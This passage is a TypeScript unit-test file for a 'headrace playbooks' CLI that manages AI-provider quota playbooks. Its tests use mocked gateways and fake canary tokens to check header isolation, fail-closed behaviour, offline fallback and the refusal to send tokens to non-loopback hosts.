import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  type AccountRecord,
  AuthBroker,
  HeadraceStore,
  type LocalTelemetrySnapshot,
  PLAYBOOK_FAILOVER_ALERT_RULE_ID,
  PLAYBOOK_IDS,
  type PlaybookApplyResult,
  type PlaybookPreview,
  type PlaybooksOverview,
  QuotaTrajectoryTracker,
  createDemoPool,
  evaluatePlaybooks,
  loadGuardrailsConfig,
  loadNotificationsConfig,
  previewPlaybook,
  saveNotificationsConfig,
} from "@headrace/core";
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  formatPlaybookApplyText,
  formatPlaybookShowText,
  runPlaybooksCommand,
} from "../src/playbooksCommand.js";

const NOW_MS = Date.parse("2026-12-31T14:00:00.000Z");

// Dynamically assembled synthetic secrets (every chunk strictly < 16 chars; zero static 20+-char literals).
const SYNTH_AUTH_TOKEN = ["hrgw", "pbCliAuth", "987654321"].join("_");
const SYNTH_ADMIN_TOKEN = ["hrgw", "pbCliAdmin", "554433221"].join("_");
const SYNTH_CUSTOM_TOKEN = ["PbCustomTok", "Alpha", "9911"].join("-");
const SYNTH_SK_PROJ = ["sk", "proj", "PbCanary", "ABC123456"].join("-");
const SYNTH_GHP = ["ghp", "PbFakeTok", "0123456789"].join("_");
const SYNTH_GLPAT = ["glpat", "PbFakeLab", "99887766"].join("-");
const SYNTH_AIZA = ["AIza", "SyPbCanary", "987654321x"].join("");
const SYNTH_AKIA = ["AKIA", "PBFAKEKEY", "12345678"].join("");
const SYNTH_WEBHOOK_SECRET_PATH = ["services", "T000PB", "B000PB", "HookSec99"].join("/");
const SYNTH_WEBHOOK_URL = `https://hooks.slack.com/${SYNTH_WEBHOOK_SECRET_PATH}`;
const SYNTH_EMAIL = ["ops", "pb-canary.test"].join("@");

const tempDirs: string[] = [];

function makeTempDir(prefix = "headrace-v22-playbooks-cli-"): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function makeCapturingIo(signal?: AbortSignal) {
  const out: string[] = [];
  const err: string[] = [];
  return {
    out,
    err,
    io: {
      stdout: (line: string) => out.push(line),
      stderr: (line: string) => err.push(line),
      ...(signal ? { signal } : {}),
    },
  };
}

function hasDisallowedAnsiOrControl(text: string): boolean {
  for (let i = 0; i < text.length; i += 1) {
    const code = text.charCodeAt(i);
    if (code === 0x0a) continue;
    if (code <= 0x1f || (code >= 0x7f && code <= 0x9f)) {
      return true;
    }
  }
  return false;
}

function emptyTelemetry(nowMs = NOW_MS): LocalTelemetrySnapshot {
  return {
    capturedAt: new Date(nowMs).toISOString(),
    providers: [],
    activeSessions: [],
    stalledSessions: [],
    usageByModel: [],
    usageByRepo: [],
    totalEstimatedCostUsd: 0,
    ollamaModels: [],
    ollamaLoadedModels: [],
    advisories: [],
  };
}

function makeBurningAndSpofPool(nowMs = NOW_MS): AccountRecord[] {
  const iso = new Date(nowMs).toISOString();
  return [
    {
      id: "claude-burn",
      label: "Claude Burn #1",
      provider: "anthropic",
      planName: "claude-max-20x",
      billingKind: "subscription",
      adapterKind: "mock",
      models: ["claude-opus-4-6", "claude-sonnet-4-6"],
      maxConcurrency: 4,
      activeTasks: 0,
      zeroDataRetention: true,
      allowedTrustTiers: ["public", "private", "regulated"],
      health: "healthy",
      reliabilityScore: 0.99,
      quota: {
        capturedAt: iso,
        source: "mock",
        windows: [
          {
            kind: "weekly",
            remainingFraction: 0.14,
            windowDurationMs: 7 * 24 * 3_600_000,
            resetsAt: new Date(nowMs + 5.5 * 24 * 3_600_000).toISOString(),
          },
        ],
      },
    },
    {
      id: "codex-exhausted",
      label: "Codex Exhausted #1",
      provider: "openai",
      planName: "chatgpt-pro",
      billingKind: "subscription",
      adapterKind: "mock",
      models: ["gpt-5.4", "gpt-5.3-codex"],
      maxConcurrency: 4,
      activeTasks: 0,
      zeroDataRetention: true,
      allowedTrustTiers: ["public", "private", "regulated"],
      health: "throttled_weekly",
      reliabilityScore: 0.97,
      quota: {
        capturedAt: iso,
        source: "mock",
        windows: [
          {
            kind: "weekly",
            remainingFraction: 0.01,
            windowDurationMs: 7 * 24 * 3_600_000,
            resetsAt: new Date(nowMs + 4 * 24 * 3_600_000).toISOString(),
          },
        ],
      },
    },
    {
      id: "gemini-surplus",
      label: "Gemini Surplus #1",
      provider: "google",
      planName: "google-ai-ultra",
      billingKind: "subscription",
      adapterKind: "mock",
      models: ["gemini-2.5-pro", "gemini-2.5-flash"],
      maxConcurrency: 4,
      activeTasks: 0,
      zeroDataRetention: false,
      allowedTrustTiers: ["public", "private"],
      health: "healthy",
      reliabilityScore: 0.98,
      quota: {
        capturedAt: iso,
        source: "mock",
        windows: [
          {
            kind: "daily",
            remainingFraction: 0.85,
            windowDurationMs: 24 * 3_600_000,
            resetsAt: new Date(nowMs + 3 * 3_600_000).toISOString(),
          },
        ],
      },
    },
    {
      id: "claude-expired",
      label: "Claude Expired #2",
      provider: "anthropic",
      planName: "claude-pro",
      billingKind: "subscription",
      adapterKind: "mock",
      models: ["claude-sonnet-4-6"],
      maxConcurrency: 2,
      activeTasks: 0,
      zeroDataRetention: true,
      allowedTrustTiers: ["public", "private"],
      health: "auth_expired",
      reliabilityScore: 0.95,
      quota: {
        capturedAt: iso,
        source: "mock",
        windows: [],
      },
    },
  ];
}

function makeEconnRefusedFetch(): typeof fetch {
  return (async () => {
    const err = new TypeError("fetch failed");
    (err as Error & { cause?: { code: string } }).cause = { code: "ECONNREFUSED" };
    throw err;
  }) as typeof fetch;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe("v2.2.0 Phase 3 CLI: headrace playbooks (packages/cli/src/playbooksCommand.ts)", () => {
  it("prints usage for --help and executes list/show/preview/apply via mocked loopback gateway with Bearer vs Bearer+Admin header isolation", async () => {
    const tmpRoot = makeTempDir();
    const home = path.join(tmpRoot, "headrace-home");
    const plistDir = path.join(tmpRoot, "empty-plists");
    const vaultDir = path.join(home, "vault");
    fs.mkdirSync(vaultDir, { recursive: true, mode: 0o700 });
    fs.mkdirSync(plistDir, { recursive: true });
    const authTokenFile = path.join(vaultDir, "gateway-auth.token");
    const adminTokenFile = path.join(vaultDir, "gateway-admin.token");
    fs.writeFileSync(authTokenFile, `${SYNTH_AUTH_TOKEN}\n`, { mode: 0o600 });
    fs.writeFileSync(adminTokenFile, `${SYNTH_ADMIN_TOKEN}\n`, { mode: 0o600 });

    const store = new HeadraceStore(home);
    store.initDirs();

    const pool = makeBurningAndSpofPool(NOW_MS);
    const sampleOverview = evaluatePlaybooks({
      accounts: pool,
      nowMs: NOW_MS,
      homeDir: tmpRoot,
    });
    const samplePreview = previewPlaybook("mitigate_burn_fast", {
      accounts: pool,
      nowMs: NOW_MS,
      homeDir: tmpRoot,
    });
    if (!samplePreview.plannedDiff) {
      throw new Error("Expected plannedDiff for mitigate_burn_fast fixture");
    }
    const sampleApplyResult: PlaybookApplyResult = {
      schemaVersion: 1,
      appliedAt: new Date(NOW_MS).toISOString(),
      playbookId: "mitigate_burn_fast",
      title: "Mitigate Fast Quota Burn",
      applied: true,
      target: "guardrails",
      summary: samplePreview.plannedDiff.summary,
      changes: samplePreview.plannedDiff.changes,
      before: samplePreview.plannedDiff.before,
      after: samplePreview.plannedDiff.after,
      recommendedCommands: samplePreview.recommendedCommands,
    };

    // 1. --help
    const helpCap = makeCapturingIo();
    const helpCode = await runPlaybooksCommand({
      positionals: [],
      flags: { help: true },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: helpCap.io,
      deps: { watchEnv: { HOME: tmpRoot } },
    });
    expect(helpCode).toBe(0);
    const helpText = helpCap.out.join("\n");
    expect(helpText).toContain("headrace playbooks [list]");
    expect(helpText).toContain("headrace playbooks show <id>");
    expect(helpText).toContain("headrace playbooks preview <id>");
    expect(helpText).toContain("headrace playbooks apply <id>");
    for (const id of PLAYBOOK_IDS) {
      expect(helpText).toContain(id);
    }

    const calls: Array<{
      url: string;
      method?: string;
      headers?: Record<string, string>;
      redirect?: RequestRedirect;
      signal?: AbortSignal | null;
      body?: string;
    }> = [];

    const mockFetch: typeof fetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      calls.push({
        url,
        method: init?.method,
        headers: init?.headers as Record<string, string> | undefined,
        redirect: init?.redirect,
        signal: init?.signal,
        body: typeof init?.body === "string" ? init.body : undefined,
      });

      if (url.endsWith("/api/playbooks") && init?.method === "GET") {
        return new Response(JSON.stringify(sampleOverview), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      if (url.endsWith("/api/playbooks/mitigate_burn_fast/preview") && init?.method === "POST") {
        return new Response(JSON.stringify(samplePreview), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      if (url.endsWith("/api/playbooks/mitigate_burn_fast/apply") && init?.method === "POST") {
        return new Response(JSON.stringify(sampleApplyResult), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      return new Response(JSON.stringify({ error: "Not found" }), { status: 404 });
    }) as typeof fetch;

    const envWithAdmin = {
      HOME: tmpRoot,
      HEADRACE_ADMIN_TOKEN: SYNTH_ADMIN_TOKEN,
    };

    // 2. `list` (default empty positionals, --json) -> GET /api/playbooks, Bearer ONLY (ZERO admin header!)
    const listCap = makeCapturingIo();
    const listCode = await runPlaybooksCommand({
      positionals: [],
      flags: {
        json: true,
        gateway: "http://127.0.0.1:7842",
        "auth-token-file": authTokenFile,
        "admin-token-file": adminTokenFile,
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: listCap.io,
      deps: { fetch: mockFetch, watchEnv: envWithAdmin },
    });
    expect(listCode).toBe(0);
    expect(calls[0]?.url).toBe("http://127.0.0.1:7842/api/playbooks");
    expect(calls[0]?.method).toBe("GET");
    expect(calls[0]?.headers?.authorization).toBe(`Bearer ${SYNTH_AUTH_TOKEN}`);
    expect(calls[0]?.headers?.["x-headrace-admin-token"]).toBeUndefined();
    expect(calls[0]?.redirect).toBe("error");
    expect(calls[0]?.signal).toBeDefined();
    const parsedOverview = JSON.parse(listCap.out.join("\n")) as PlaybooksOverview;
    expect(parsedOverview.total).toBe(6);
    expect(parsedOverview.playbooks.map((p) => p.id)).toEqual([...PLAYBOOK_IDS]);

    // 3. `show mitigate_burn_fast` (text) -> GET /api/playbooks, Bearer ONLY (ZERO admin header!)
    const showCap = makeCapturingIo();
    const showCode = await runPlaybooksCommand({
      positionals: ["show", "mitigate_burn_fast"],
      flags: {
        gateway: "http://127.0.0.1:7842",
        "auth-token-file": authTokenFile,
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: showCap.io,
      deps: { fetch: mockFetch, watchEnv: envWithAdmin },
    });
    expect(showCode).toBe(0);
    expect(calls[1]?.url).toBe("http://127.0.0.1:7842/api/playbooks");
    expect(calls[1]?.method).toBe("GET");
    expect(calls[1]?.headers?.authorization).toBe(`Bearer ${SYNTH_AUTH_TOKEN}`);
    expect(calls[1]?.headers?.["x-headrace-admin-token"]).toBeUndefined();
    const showOut = showCap.out.join("\n");
    expect(showOut).toContain("Playbook: Mitigate Fast Quota Burn (mitigate_burn_fast)");
    expect(showOut).toContain("Planned Monotonic Diff (target: guardrails):");
    expect(hasDisallowedAnsiOrControl(showOut)).toBe(false);

    // 4. `preview mitigate_burn_fast` (--json) -> POST /api/playbooks/:id/preview, Bearer ONLY (ZERO admin header!)
    const previewCap = makeCapturingIo();
    const previewCode = await runPlaybooksCommand({
      positionals: ["preview", "mitigate_burn_fast"],
      flags: {
        json: true,
        gateway: "http://127.0.0.1:7842",
        "auth-token-file": authTokenFile,
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: previewCap.io,
      deps: { fetch: mockFetch, watchEnv: envWithAdmin },
    });
    expect(previewCode).toBe(0);
    expect(calls[2]?.url).toBe("http://127.0.0.1:7842/api/playbooks/mitigate_burn_fast/preview");
    expect(calls[2]?.method).toBe("POST");
    expect(calls[2]?.headers?.authorization).toBe(`Bearer ${SYNTH_AUTH_TOKEN}`);
    expect(calls[2]?.headers?.["x-headrace-admin-token"]).toBeUndefined();
    expect(calls[2]?.headers?.["content-type"]).toBe("application/json");
    expect(calls[2]?.body).toBe("{}");
    const parsedPreview = JSON.parse(previewCap.out.join("\n")) as PlaybookPreview;
    expect(parsedPreview.playbook.id).toBe("mitigate_burn_fast");
    expect(parsedPreview.canApply).toBe(true);

    // 5. `apply mitigate_burn_fast` with explicit --admin-token-file -> BOTH Bearer AND X-Headrace-Admin-Token!
    const applyCap = makeCapturingIo();
    const applyCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: {
        json: true,
        gateway: "http://127.0.0.1:7842",
        "auth-token-file": authTokenFile,
        "admin-token-file": adminTokenFile,
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: applyCap.io,
      deps: { fetch: mockFetch, watchEnv: { HOME: tmpRoot } },
    });
    expect(applyCode).toBe(0);
    expect(calls[3]?.url).toBe("http://127.0.0.1:7842/api/playbooks/mitigate_burn_fast/apply");
    expect(calls[3]?.method).toBe("POST");
    expect(calls[3]?.headers?.authorization).toBe(`Bearer ${SYNTH_AUTH_TOKEN}`);
    expect(calls[3]?.headers?.["x-headrace-admin-token"]).toBe(SYNTH_ADMIN_TOKEN);
    expect(calls[3]?.headers?.["content-type"]).toBe("application/json");
    expect(calls[3]?.body).toBe("{}");
    expect(calls[3]?.redirect).toBe("error");
    const parsedApply = JSON.parse(applyCap.out.join("\n")) as PlaybookApplyResult;
    expect(parsedApply.applied).toBe(true);
    expect(parsedApply.playbookId).toBe("mitigate_burn_fast");
    expect(parsedApply.target).toBe("guardrails");

    // 6. `apply mitigate_burn_fast` text mode with auto-discovered vault tokens on loopback (no explicit token files)
    const autoApplyCap = makeCapturingIo();
    const autoApplyCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: {
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: autoApplyCap.io,
      deps: { fetch: mockFetch, watchEnv: { HOME: tmpRoot } },
    });
    expect(autoApplyCode).toBe(0);
    expect(calls[4]?.url).toBe("http://127.0.0.1:7842/api/playbooks/mitigate_burn_fast/apply");
    expect(calls[4]?.headers?.authorization).toBe(`Bearer ${SYNTH_AUTH_TOKEN}`);
    expect(calls[4]?.headers?.["x-headrace-admin-token"]).toBe(SYNTH_ADMIN_TOKEN);
    const autoApplyText = autoApplyCap.out.join("\n");
    expect(autoApplyText).toContain("Playbook Applied: Mitigate Fast Quota Burn");
    expect(autoApplyText).toContain("Applied Changes:");
    expect(hasDisallowedAnsiOrControl(autoApplyText)).toBe(false);

    // Direct formatter sanity checks
    expect(formatPlaybookShowText(samplePreview, tmpRoot)).toContain("Category:");
    expect(formatPlaybookApplyText(sampleApplyResult, tmpRoot)).toContain(
      "Target:       guardrails",
    );
  });

  it("explicit --gateway FAILS CLOSED on apply (ECONNREFUSED -> exit 1 + ZERO local disk mutation!)", async () => {
    const tmpRoot = makeTempDir();
    const home = path.join(tmpRoot, "headrace-home");
    const plistDir = path.join(tmpRoot, "empty-plists");
    fs.mkdirSync(plistDir, { recursive: true });
    const store = new HeadraceStore(home);
    store.initDirs();
    store.savePool(makeBurningAndSpofPool(NOW_MS));

    expect(fs.existsSync(store.guardrailsPath)).toBe(false);
    expect(fs.existsSync(store.notificationsPath)).toBe(false);

    // 1. Explicit loopback --gateway on `apply mitigate_burn_fast` with ECONNREFUSED -> exit 1, ZERO guardrails.json written!
    const burnCap = makeCapturingIo();
    const burnCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: {
        gateway: "http://127.0.0.1:17842",
        "plist-dir": plistDir,
        json: true,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: burnCap.io,
      deps: {
        fetch: makeEconnRefusedFetch(),
        watchEnv: { HOME: tmpRoot },
        collectLocalTelemetry: async () => emptyTelemetry(NOW_MS),
      },
    });
    expect(burnCode).toBe(1);
    expect(burnCap.out).toEqual([]);
    expect(burnCap.err.join("\n").length).toBeGreaterThan(0);
    expect(fs.existsSync(store.guardrailsPath)).toBe(false);

    // 2. Explicit loopback --gateway on `apply close_failover_spof` with ECONNREFUSED -> exit 1, ZERO notifications.json written!
    const spofCap = makeCapturingIo();
    const spofCode = await runPlaybooksCommand({
      positionals: ["apply", "close_failover_spof"],
      flags: {
        gateway: "http://localhost:17842",
        "plist-dir": plistDir,
      },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: spofCap.io,
      deps: {
        fetch: makeEconnRefusedFetch(),
        watchEnv: { HOME: tmpRoot },
        collectLocalTelemetry: async () => emptyTelemetry(NOW_MS),
      },
    });
    expect(spofCode).toBe(1);
    expect(spofCap.out).toEqual([]);
    expect(fs.existsSync(store.notificationsPath)).toBe(false);

    // 3. Auto-discovered loopback `apply` on TimeoutError (mid-flight ambiguity) also fails closed with ZERO disk write!
    const timeoutCap = makeCapturingIo();
    const timeoutCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: { "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: timeoutCap.io,
      deps: {
        fetch: (async () => {
          const err = new Error("The operation timed out.");
          err.name = "TimeoutError";
          throw err;
        }) as typeof fetch,
        watchEnv: { HOME: tmpRoot },
        collectLocalTelemetry: async () => emptyTelemetry(NOW_MS),
      },
    });
    expect(timeoutCode).toBe(1);
    expect(timeoutCap.out).toEqual([]);
    expect(fs.existsSync(store.guardrailsPath)).toBe(false);
  });

  it("auto-falls back offline for list/show/preview/apply when auto-discovered loopback gateway is unreachable (ECONNREFUSED), and preserves monotonic + webhook safety", async () => {
    const tmpRoot = makeTempDir();
    const home = path.join(tmpRoot, "headrace-home");
    const plistDir = path.join(tmpRoot, "empty-plists");
    fs.mkdirSync(plistDir, { recursive: true });
    const store = new HeadraceStore(home);
    store.initDirs();
    store.savePool(makeBurningAndSpofPool(NOW_MS));

    // Seed an existing webhook notification rule so we verify close_failover_spof preserves it & never leaks its secret URL
    await saveNotificationsConfig(
      store,
      {
        enabled: false,
        allowedWebhookHosts: ["hooks.slack.com"],
        rules: [
          {
            id: "slack-existing",
            enabled: true,
            channel: "webhook",
            events: ["quota_exhausted"],
            minSeverity: "critical",
            webhookUrl: SYNTH_WEBHOOK_URL,
            webhookFormat: "slack_text",
          },
        ],
      },
      { mode: "replace", nowMs: NOW_MS, homeDir: tmpRoot },
    );

    const commonDeps = {
      fetch: makeEconnRefusedFetch(),
      watchEnv: { HOME: tmpRoot },
      nowMs: () => NOW_MS,
      collectLocalTelemetry: async () => emptyTelemetry(NOW_MS),
      probeHostHeadroom: () => ({ admitted: true, reasons: [] }),
    };

    // 1. Offline auto-fallback `list --json`
    const listCap = makeCapturingIo();
    const listCode = await runPlaybooksCommand({
      positionals: ["list"],
      flags: { json: true, "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: listCap.io,
      deps: commonDeps,
    });
    expect(listCode).toBe(0);
    const listRaw = listCap.out.join("\n");
    expect(listRaw).not.toContain(SYNTH_WEBHOOK_SECRET_PATH);
    expect(listRaw).not.toContain(SYNTH_WEBHOOK_URL);
    const overview = JSON.parse(listRaw) as PlaybooksOverview;
    expect(overview.total).toBe(6);
    expect(overview.autoApplicable).toBe(2);
    expect(overview.playbooks.find((p) => p.id === "mitigate_burn_fast")?.canApply).toBe(true);
    expect(overview.playbooks.find((p) => p.id === "close_failover_spof")?.canApply).toBe(true);
    expect(overview.playbooks.find((p) => p.id === "remediate_auth_expiry")?.status).toBe(
      "manual_only",
    );
    expect(overview.playbooks.find((p) => p.id === "drain_expiring_surplus")?.status).toBe(
      "advisory_only",
    );

    // 2. Offline auto-fallback `show mitigate_burn_fast`
    const showCap = makeCapturingIo();
    const showCode = await runPlaybooksCommand({
      positionals: ["show", "mitigate_burn_fast"],
      flags: { "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: showCap.io,
      deps: commonDeps,
    });
    expect(showCode).toBe(0);
    expect(showCap.out.join("\n")).toContain("Playbook: Mitigate Fast Quota Burn");
    expect(showCap.out.join("\n")).toContain("Can Apply:    yes (monotonic safe config)");

    // 3. Offline auto-fallback `preview mitigate_burn_fast --json` (read-only: zero guardrails.json written!)
    const prevCap = makeCapturingIo();
    const prevCode = await runPlaybooksCommand({
      positionals: ["preview", "mitigate_burn_fast"],
      flags: { json: true, "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: prevCap.io,
      deps: commonDeps,
    });
    expect(prevCode).toBe(0);
    expect(fs.existsSync(store.guardrailsPath)).toBe(false);
    const preview = JSON.parse(prevCap.out.join("\n")) as PlaybookPreview;
    expect(preview.canApply).toBe(true);
    expect(preview.plannedDiff?.target).toBe("guardrails");

    // 4. Offline auto-fallback `apply mitigate_burn_fast --json` (NO --gateway -> mutates local store monotonically)
    const applyBurnCap = makeCapturingIo();
    const applyBurnCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: { json: true, "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: applyBurnCap.io,
      deps: commonDeps,
    });
    expect(applyBurnCode).toBe(0);
    const applyBurn = JSON.parse(applyBurnCap.out.join("\n")) as PlaybookApplyResult;
    expect(applyBurn.applied).toBe(true);
    expect(applyBurn.target).toBe("guardrails");
    const savedGuardrails = loadGuardrailsConfig(store);
    expect(savedGuardrails.enabled).toBe(true);
    expect(savedGuardrails.defaultReserveFloorPct).toBe(20);
    expect(savedGuardrails.providerReserveFloors?.anthropic).toBe(25);
    expect(savedGuardrails.providerReserveFloors?.openai).toBe(30);

    // 5. Re-applying `mitigate_burn_fast` offline returns exit 1 (409 already_satisfied)
    const repeatCap = makeCapturingIo();
    const repeatCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: { "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: repeatCap.io,
      deps: commonDeps,
    });
    expect(repeatCode).toBe(1);
    expect(repeatCap.err.join("\n")).toContain("already satisfied");

    // 6. Offline auto-fallback `apply close_failover_spof` preserves webhook rule & never leaks webhook URL
    const applySpofCap = makeCapturingIo();
    const applySpofCode = await runPlaybooksCommand({
      positionals: ["apply", "close_failover_spof"],
      flags: { json: true, "plist-dir": plistDir },
      store,
      homeOverride: home,
      nowMs: NOW_MS,
      io: applySpofCap.io,
      deps: commonDeps,
    });
    expect(applySpofCode).toBe(0);
    const applySpofRaw = applySpofCap.out.join("\n");
    expect(applySpofRaw).not.toContain(SYNTH_WEBHOOK_SECRET_PATH);
    expect(applySpofRaw).not.toContain(SYNTH_WEBHOOK_URL);
    const applySpof = JSON.parse(applySpofRaw) as PlaybookApplyResult;
    expect(applySpof.applied).toBe(true);
    expect(applySpof.target).toBe("notifications");

    const savedNotif = loadNotificationsConfig(store, tmpRoot);
    expect(savedNotif.enabled).toBe(true);
    expect(savedNotif.rules.find((r) => r.id === PLAYBOOK_FAILOVER_ALERT_RULE_ID)?.channel).toBe(
      "macos",
    );
    expect(savedNotif.rules.find((r) => r.id === "slack-existing")?.webhookUrl).toBe(
      SYNTH_WEBHOOK_URL,
    );

    // 7. Manual and advisory playbooks fail with exit 1 offline
    for (const nonMutable of ["remediate_auth_expiry", "drain_expiring_surplus"]) {
      const cap = makeCapturingIo();
      const code = await runPlaybooksCommand({
        positionals: ["apply", nonMutable],
        flags: { "plist-dir": plistDir },
        store,
        homeOverride: home,
        nowMs: NOW_MS,
        io: cap.io,
        deps: commonDeps,
      });
      expect(code).toBe(1);
      expect(cap.out).toEqual([]);
      expect(cap.err.join("\n")).toContain("cannot be auto-applied");
    }
  });

  it("never calls helpers.loadHydratedPoolContext, fabricates zero demo accounts, and creates ZERO files on an empty $HEADRACE_HOME", async () => {
    const tmpRoot = makeTempDir();
    const emptyHome = path.join(tmpRoot, "nonexistent-empty-home");
    const emptyStore = new HeadraceStore(emptyHome);
    expect(fs.existsSync(emptyHome)).toBe(false);

    const demoFabricatorSpy = vi.fn((s: HeadraceStore, atMs: number) => {
      const demo = createDemoPool(atMs);
      const authBroker = new AuthBroker({ lockDir: s.locksDir });
      const trajectoryTracker = new QuotaTrajectoryTracker();
      trajectoryTracker.recordPool(demo, atMs);
      return {
        pool: demo,
        authBroker,
        trajectoryTracker,
        customModels: s.loadCustomModels(),
      };
    });

    const offlineDeps = {
      nowMs: () => NOW_MS,
      watchEnv: { HOME: tmpRoot },
      collectLocalTelemetry: async () => emptyTelemetry(NOW_MS),
      probeHostHeadroom: () => ({ admitted: true, reasons: [] }),
    };

    // 1. `list --json`
    const listCap = makeCapturingIo();
    const listCode = await runPlaybooksCommand({
      positionals: [],
      flags: { json: true, home: emptyHome },
      store: emptyStore,
      nowMs: NOW_MS,
      io: listCap.io,
      helpers: { loadHydratedPoolContext: demoFabricatorSpy },
      deps: offlineDeps,
    });
    expect(listCode).toBe(0);
    expect(demoFabricatorSpy).not.toHaveBeenCalled();
    expect(fs.existsSync(emptyHome)).toBe(false);
    const overview = JSON.parse(listCap.out.join("\n")) as PlaybooksOverview;
    expect(overview.total).toBe(6);
    expect(overview.applicable).toBe(0);
    expect(overview.satisfied).toBe(6);
    expect(overview.autoApplicable).toBe(0);

    // 2. `show` and `preview` also leave emptyHome completely untouched
    for (const sub of ["show", "preview"] as const) {
      const cap = makeCapturingIo();
      const code = await runPlaybooksCommand({
        positionals: [sub, "mitigate_burn_fast"],
        flags: { json: true, home: emptyHome },
        store: emptyStore,
        nowMs: NOW_MS,
        io: cap.io,
        helpers: { loadHydratedPoolContext: demoFabricatorSpy },
        deps: offlineDeps,
      });
      expect(code).toBe(0);
      expect(fs.existsSync(emptyHome)).toBe(false);
      const parsed = JSON.parse(cap.out.join("\n")) as PlaybookPreview;
      expect(parsed.canApply).toBe(false);
      expect(parsed.conflictReason).toBe("already_satisfied");
    }

    // 3. `apply` on emptyHome exits 1 (already_satisfied) and STILL creates ZERO files/dirs!
    const applyCap = makeCapturingIo();
    const applyCode = await runPlaybooksCommand({
      positionals: ["apply", "mitigate_burn_fast"],
      flags: { home: emptyHome },
      store: emptyStore,
      nowMs: NOW_MS,
      io: applyCap.io,
      helpers: { loadHydratedPoolContext: demoFabricatorSpy },
      deps: offlineDeps,
    });
    expect(applyCode).toBe(1);
    expect(demoFabricatorSpy).not.toHaveBeenCalled();
    expect(fs.existsSync(emptyHome)).toBe(false);
  });

  it("refuses --auth-token-file and --admin-token-file for non-loopback --gateway URLs BEFORE reading disk, and never falls back offline for non-loopback", async () => {
    const tmpRoot = makeTempDir();
    const home = path.join(tmpRoot, "headrace-home");
    const store = new HeadraceStore(home);
    store.initDirs();
    store.savePool(makeBurningAndSpofPool(NOW_MS));

    const fakeAuthFile = path.join(tmpRoot, "nonexistent-auth.token");
    const fakeAdminFile = path.join(tmpRoot, "nonexistent-admin.token");
    const readTokenSpy = vi.fn(() => SYNTH_AUTH_TOKEN);
    const fetchSpy = vi.fn();

    const remoteUrls = [
      "https://remote.example.com",
      "https://192.168.1.50:7842",
      "https://gateway.internal.example",
    ];

    for (const remoteUrl of remoteUrls) {
      // Pre-read refusal for --auth-token-file
      const capAuth = makeCapturingIo();
      const codeAuth = await runPlaybooksCommand({
        positionals: ["list"],
        flags: {
          gateway: remoteUrl,
          "auth-token-file": fakeAuthFile,
        },
        store,
        homeOverride: home,
        nowMs: NOW_MS,
        io: capAuth.io,
        helpers: { readGatewayTokenFile: readTokenSpy },
        deps: { fetch: fetchSpy as unknown as typeof fetch, watchEnv: { HOME: tmpRoot } },
      });
      expect(codeAuth, `expected pre-read auth refusal for ${remoteUrl}`).toBe(1);
      expect(readTokenSpy).not.toHaveBeenCalled();
      expect(fetchSpy).not.toHaveBeenCalled();
      expect(capAuth.err.join("\n")).toContain("non-loopback");
      expect(capAuth.err.join("\n")).not.toContain(tmpRoot);

      // Pre-read refusal for --admin-token-file (on both apply and read-only preview)
      for (const pos of [
        ["apply", "mitigate_burn_fast"],
        ["preview", "mitigate_burn_fast"],
      ]) {
        const capAdmin = makeCapturingIo();
        const codeAdmin = await runPlaybooksCommand({
          positionals: pos,
          flags: {
            gateway: remoteUrl,
            "admin-token-file": fakeAdminFile,
          },
          store,
          homeOverride: home,
          nowMs: NOW_MS,
          io: capAdmin.io,
          helpers: { readGatewayTokenFile: readTokenSpy },
          deps: { fetch: fetchSpy as unknown as typeof fetch, watchEnv: { HOME: tmpRoot } },
        });
        expect(codeAdmin, `expected pre-read admin refusal for ${remoteUrl} (${pos[0]})`).toBe(1);
        expect(readTokenSpy).not.toHaveBeenCalled();
        expect(fetchSpy).not.toHaveBeenCalled();
        expect(capAdmin.err.join("\n")).toContain("non-loopback");
      }
    }

    // Non-loopback WITHOUT token file flags: NEVER sends env auth/admin tokens and NEVER falls back offline!
    let capturedHeaders: Record<string, string> | undefined;
    const remoteFailFetch: typeof fetch = (async (_url, init) => {
      capturedHeaders = init?.headers as Record<string, string> | undefined;
      const err = new TypeError("fetch failed");
      (err as Error & { cause?: { code: string } }).cause = { code: "ECONNREFUSED" };
      throw err;
    }) as typeof fetch;

    for (const pos of [
      ["list"],
      ["preview", "mitigate_burn_fast"],
      ["apply", "mitigate_burn_fast"],
    ]) {
      capturedHeaders = undefined;
      const cap = makeCapturingIo();
      const code = await runPlaybooksCommand({
        positionals: pos,
